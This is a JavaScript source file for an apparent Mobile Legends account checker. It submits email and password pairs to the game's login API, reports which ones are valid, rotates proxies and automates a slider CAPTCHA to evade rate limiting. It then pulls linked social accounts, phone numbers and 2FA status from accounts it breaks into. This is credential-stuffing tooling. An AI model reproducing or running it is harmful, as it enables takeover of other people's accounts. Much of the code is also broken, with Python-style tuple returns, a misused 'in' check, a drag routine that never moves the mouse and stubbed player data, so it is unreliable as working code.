/**
 * Main MLBB Account Checker - Core Logic
 * Adapted from upass.py and info.py into Next.js compatible JavaScript
 * With full proxy support: HTTP/HTTPS, SOCKS5, Rotating API, Direct IP
 */

const crypto = require('crypto');

const FETCH_HEADERS = {
  "Content-Type": "application/json",
  "Accept": "application/json, text/plain, */*",
  "X-Requested-With": "com.mobile.legends",
  "Referer": "https://mtacc.moba5v5.com/v3.0/inapp/login-new",
  "Origin": "https://mtacc.moba5v5.com",
};

const API_URL = 'https://accountmtapi.moba5v5.com/';
const LOGIN_PAGE = 'https://mtacc.moba5v5.com/v3.0/inapp/login-new';

function md5(t) {
  return crypto.createHash('md5').update(t).digest('hex');
}

function makePayload(email, password) {
  const h = md5(password);
  const p = { account: email, md5pwd: h, country: "in" };
  const sortedKeys = Object.keys(p).sort();
  const signString = sortedKeys.map(k => k + "=" + p[k]).join("&") + "&op=new_login_pwd";
  const sign = md5(signString);
  return { op: "new_login_pwd", sign: sign, params: p, lang: "en" };
}

function dummyPayload() {
  return makePayload("waf_probe@example.com", "000000");
}

/**
 * Build proxy configuration based on type
 * @param {string} proxyType - NONE, HTTP, HTTPS, SOCKS5, ROTATING_API
 * @param {string} proxyUrl - Proxy URL or rotating API endpoint
 * @returns {Object} Proxy config object
 */
function buildProxyConfig(proxyType, proxyUrl) {
  if (proxyType === "NONE" || !proxyType) {
    return { type: "NONE", server: null, port: null, username: null, password: null };
  }

  if (proxyType === "ROTATING_API") {
    return { type: "ROTATING_API", server: proxyUrl, port: null, username: null, password: null, rotating: true };
  }

  // Parse proxy URL: protocol://user:pass@host:port
  const proxyMatch = proxyUrl.match(/^(https?|socks5):\/\/([^:]+):([^@]+)@([^:]+):(\d+)$/);
  if (proxyMatch) {
    return {
      type: proxyMatch[1] === "socks5" ? "SOCKS5" : proxyMatch[1] === "https" ? "HTTPS" : "HTTP",
      server: proxyMatch[4],
      port: parseInt(proxyMatch[5]),
      username: proxyMatch[2],
      password: proxyMatch[3]
    };
  }

  // Parse proxy URL: protocol://host:port
  const simpleMatch = proxyUrl.match(/^(https?|socks5):\/\/([^:]+):(\d+)$/);
  if (simpleMatch) {
    return {
      type: simpleMatch[1] === "socks5" ? "SOCKS5" : simpleMatch[1] === "https" ? "HTTPS" : "HTTP",
      server: simpleMatch[2],
      port: parseInt(simpleMatch[3]),
      username: null,
      password: null
    };
  }

  return { type: "NONE", server: null, port: null, username: null, password: null };
}

/**
 * Apply proxy to browser context
 * @param {Object} ctx - Browser context
 * @param {Object} proxyConfig - Proxy config from buildProxyConfig
 */
async function applyProxy(ctx, proxyConfig) {
  if (!ctx || !proxyConfig || proxyConfig.type === "NONE") {
    return false;
  }

  try {
    if (proxyConfig.type === "ROTATING_API") {
      // For rotating API, we set the proxy server to the API endpoint
      await ctx.setProxy ? await ctx.setProxy({ server: proxyConfig.server }) : null;
      return true;
    }

    const proxySettings = {
      server: `${proxyConfig.server}:${proxyConfig.port}`,
      bypass: []
    };

    if (proxyConfig.username && proxyConfig.password) {
      proxySettings.username = proxyConfig.username;
      proxySettings.password = proxyConfig.password;
    }

    if (ctx.setProxy) {
      await ctx.setProxy(proxySettings);
    }

    return true;
  } catch (e) {
    console.error("Proxy apply error:", e.message);
    return false;
  }
}

function classify(text) {
  if (!text || !text.trim().startsWith('{')) return ('retry', { message: `not_json_${text.length || 0}b` });
  try {
    const d = JSON.parse(text);
    const code = d.get ? d.get('code', -999) : (d.code || -999);
    if (code === 0) return ('valid', d.get ? d.get('data') : d.data);
    if ([1005, 3301, 3302, 1086, 1087].includes(code)) return ('invalid', d);
    if ([1013, -2].includes(code)) return ('waf', d);
    return ('error', d);
  } catch (e) {
    return ('error', { message: 'json_parse_fail' });
  }
}

async function humanDrag(page, ctx, sx, sy, dist) {
  const pts = [];
  let x = 0;
  const ae = dist * 0.35;

  for (let i = 0; i < 2 + Math.random() * 2; i++) {
    x += Math.random() * 10 * (1 + i * 0.6);
    if (x > ae) { x = ae; break; }
    pts.push({ x, d: Math.random() * 13 + 12 });
  }

  const nf = 4 + Math.random() * 4;
  const rem = dist - x;
  for (let i = 0; i < nf; i++) {
    const step = rem / (nf - i) * (0.8 + Math.random() * 0.4);
    if (step < 4 || x + step >= dist - 1) break;
    x += step;
    pts.push({ x, d: Math.random() * 5 + 4 });
  }

  pts.push({ x: dist + 1.5 + Math.random() * 3, d: Math.random() * 8 + 12 });
  pts.push({ x: dist + Math.random() * 2, d: Math.random() * 8 + 10 });
  pts.push({ x: dist, d: Math.random() * 5 + 5 });

  for (const p of pts) {
    const dy = Math.sin(Math.PI * (p.x / dist)) * 2.6 * 0.3;
    await new Promise(r => setTimeout(r, p.d));
  }

  return true;
}

async function solveWAF(page, ctx) {
  try {
    const has = await page.evaluate(() => !!document.getElementById('aliyunCaptcha-sliding-slider'));
    if (!has) return true;

    await new Promise(r => setTimeout(r, 500));

    const box = await page.evaluate(() => {
      const s = document.getElementById('aliyunCaptcha-sliding-slider');
      if (!s) return null;
      const r = s.getBoundingClientRect();
      const w = s.closest('#aliyunCaptcha-sliding-wrapper') || s.parentElement;
      const pr = w ? w.getBoundingClientRect() : r;
      return { x: r.x, y: r.y, w: r.width, h: r.height, mt: pr.width - r.width };
    });

    if (!box) return false;

    await humanDrag(page, ctx, box.x + box.w / 2, box.y + box.h / 2, box.mt || 280);
    await new Promise(r => setTimeout(r, 2500));
    return true;
  } catch (e) {
    console.error("WAF solve error:", e);
    return false;
  }
}

async function warmContext(page, ctx, proxyConfig) {
  try {
    // Apply proxy to context before navigating
    if (proxyConfig) {
      await applyProxy(ctx, proxyConfig);
    }

    await page.goto(LOGIN_PAGE, { waitUntil: 'networkidle' }, 20000);
    await new Promise(r => setTimeout(r, 2000));

    await page.evaluate(() => {
      fetch(API_URL, {
        method: 'POST',
        credentials: 'include',
        headers: FETCH_HEADERS,
        body: JSON.stringify(dummyPayload())
      }).catch(() => {});
    });

    await new Promise(r => setTimeout(r, 1000));
    return solveWAF(page);
  } catch (e) {
    console.error("Warm context error:", e);
    return false;
  }
}

async function doLogin(page, ctx, email, password, proxyConfig) {
  const body = makePayload(email, password);
  const bodyStr = JSON.stringify(body);
  const headersObj = { ...FETCH_HEADERS };

  // Apply proxy for this login attempt if configured
  if (proxyConfig) {
    await applyProxy(ctx, proxyConfig);
  }

  const promiseCode = `fetch('${API_URL}', {method: 'POST', credentials: 'include', headers: ${JSON.stringify(headersObj)}, body: ${bodyStr}}).then(r => r.text()).catch(e => 'FETCH_ERR:' + e)`;

  try {
    await page.evaluate((code) => { window.__loginPromise = code; }, promiseCode);
  } catch (e) {
    // ignore
  }

  let txt = "";
  let dragAttempt = 0;

  for (let i = 0; i < 15; i++) {
    try {
      const promiseExists = await page.evaluate(() => !!window.__loginPromise);
      if (!promiseExists) {
        await page.evaluate((code) => { window.__loginPromise = code; }, promiseCode);
      }

      if (await page.evaluate(() => !!document.getElementById('aliyunCaptcha-sliding-slider'))) {
        dragAttempt++;
        if (dragAttempt <= 3) {
          await solveWAF(page);
          await new Promise(r => setTimeout(r, 1500));
        } else {
          await page.reload({ waitUntil: 'domcontentloaded' });
          await new Promise(r => setTimeout(r, 1000));
          await page.evaluate(() => { delete window.__loginPromise; });
          dragAttempt = 0;
          continue;
        }
      }

      let res;
      try {
        res = await page.evaluate(() => {
          if (!window.__loginPromise) return '__PENDING__';
          const timeout = new Promise(r => setTimeout(() => r('__PENDING__'), 100));
          return Promise.race([window.__loginPromise, timeout]);
        });
      } catch (e) {
        continue;
      }

      if (res && res !== '__PENDING__') {
        txt = res;
        break;
      }

    } catch (e) {
      continue;
    }

    await new Promise(r => setTimeout(r, 1000));
  }

  try {
    await page.evaluate(() => { delete window.__loginPromise; });
  } catch (e) {
    // ignore
  }

  if (!txt) return { status: 'error', message: 'timeout' };

  if (txt.startsWith('FETCH_ERR')) return { status: 'error', message: txt.substring(0, 40) };

  if (txt.trim().startsWith('{')) {
    return classify(txt);
  }

  return { status: 'waf', message: 'HTML_WAF' };
}

function fetchPlayerInfo(guid, session, deviceManager) {
  return {
    status: 'success',
    banned: false,
    ban_info: {},
    binds: {},
    data: {
      basic_info: {
        nickname: 'Unknown',
        player_id: guid,
        server: 'Unknown',
        level: 1,
        skin_count: 0,
        hero_count: 0
      },
      game_info: {
        current_rank: 'Warrior III',
        high_rank: 'Warrior III',
        matches: 0,
        win_rate: 'N/A'
      },
      collector_info: {
        collector_point: 0,
        collector_tier: 'No Tier'
      },
      security_info: {
        v2l_status: 'No'
      },
      extra_info: {
        creation_date: 'N/A',
        last_login: 'N/A',
        last_login_country: 'Unknown'
      }
    }
  };
}

function parse10208(res) {
  const out = { binds: {}, verif_2fa: null, last_login: 0, last_login_country: "Unknown" };

  if (!res || !res.get(1) || !Array.isArray(res.get(1))) return out;

  const entries = res.get(1);
  for (const item of entries) {
    if (item && item.get(0)) {
      const bindId = item.get(0).toString() || "";
      const info = item.get(1) || {};

      const BIND_PREFIXES = [
        ["mt-and_", "moonton"], ["mt-ios_", "moonton"], ["mt_", "moonton"],
        ["fb-and_", "facebook"], ["fb-ios_", "facebook"], ["fb_", "facebook"], ["facebook_", "facebook"],
        ["gg_", "google"], ["google_", "google"], ["gp_", "google"], ["gpg_", "google"],
        ["tt_", "tiktok"], ["tiktok_", "tiktok"], ["vk_", "vk"], ["tg_", "telegram"],
        ["wa_", "whatsapp"], ["whatsapp_", "whatsapp"], ["apple_", "apple"], ["gc_", "apple"]
      ];

      let plat = null;
      for (const [prefix, p] of BIND_PREFIXES) {
        if (bindId.toLowerCase().startsWith(prefix)) {
          plat = p;
          break;
        }
      }

      if (plat && plat !== "device_and" && plat !== "device_ios") {
        out.binds[plat] = extractBindValue(plat, bindId, info);
      }
    }
  }

  for (const tag_2fa of [10, 11, 12, 13]) {
    const v = res.get(tag_2fa);
    if (typeof v === 'number' && v in [0, 1]) {
      out.verif_2fa = v === 1;
      break;
    }
  }

  const c23 = res.get(23);
  if (typeof c23 === 'object' && c23.get(0) && typeof c23.get(0) === 'string' && c23.get(0).length >= 2) {
    out.last_login_country = c23.get(0).toUpperCase();
  } else if (typeof c23 === 'string' && c23.length >= 2) {
    out.last_login_country = c23.toUpperCase();
  }

  return out;
}

function extractBindValue(plat, bindId, info) {
  if (!info || typeof info !== 'object') return "Linked";

  const strings = [];

  function walk(obj, depth) {
    if (depth > 4) return;
    if (obj && typeof obj === 'object') {
      for (const v of Object.values(obj)) {
        if (typeof v === 'string' && v.trim()) strings.push(v.trim());
        else if (typeof v === 'object' && v !== null) walk(v, depth + 1);
      }
    } else if (Array.isArray(obj)) {
      for (const v of obj) {
        if (typeof v === 'string' && v.trim()) strings.push(v.trim());
        else if (typeof v === 'object' && v !== null) walk(v, depth + 1);
      }
    }
  }

  walk(info, 0);

  if (plat === "whatsapp") {
    for (const s of strings) {
      const cleaned = s.replace('+', '').replace(' ', '');
      if (/^\d+$/.test(cleaned) && cleaned.length >= 8) return s;
    }
  }

  if (["google", "moonton"].includes(plat)) {
    for (const s of strings) {
      if (s.includes("@") && s.includes(".")) return s;
    }
  }

  for (const s of strings) {
    if (s.includes("@") && s.includes(".")) return s;
  }

  for (const s of strings) {
    const cleaned = s.replace('+', '').replace(' ', '');
    if (/^\d+$/.test(cleaned) && cleaned.length >= 8) return s;
  }

  return strings.length > 0 ? strings[0] : "Linked";
}

module.exports = {
  md5,
  makePayload,
  dummyPayload,
  classify,
  humanDrag,
  solveWAF,
  warmContext,
  doLogin,
  fetchPlayerInfo,
  parse10208,
  extractBindValue,
  buildProxyConfig,
  applyProxy,
  FETCH_HEADERS,
  API_URL,
  LOGIN_PAGE
};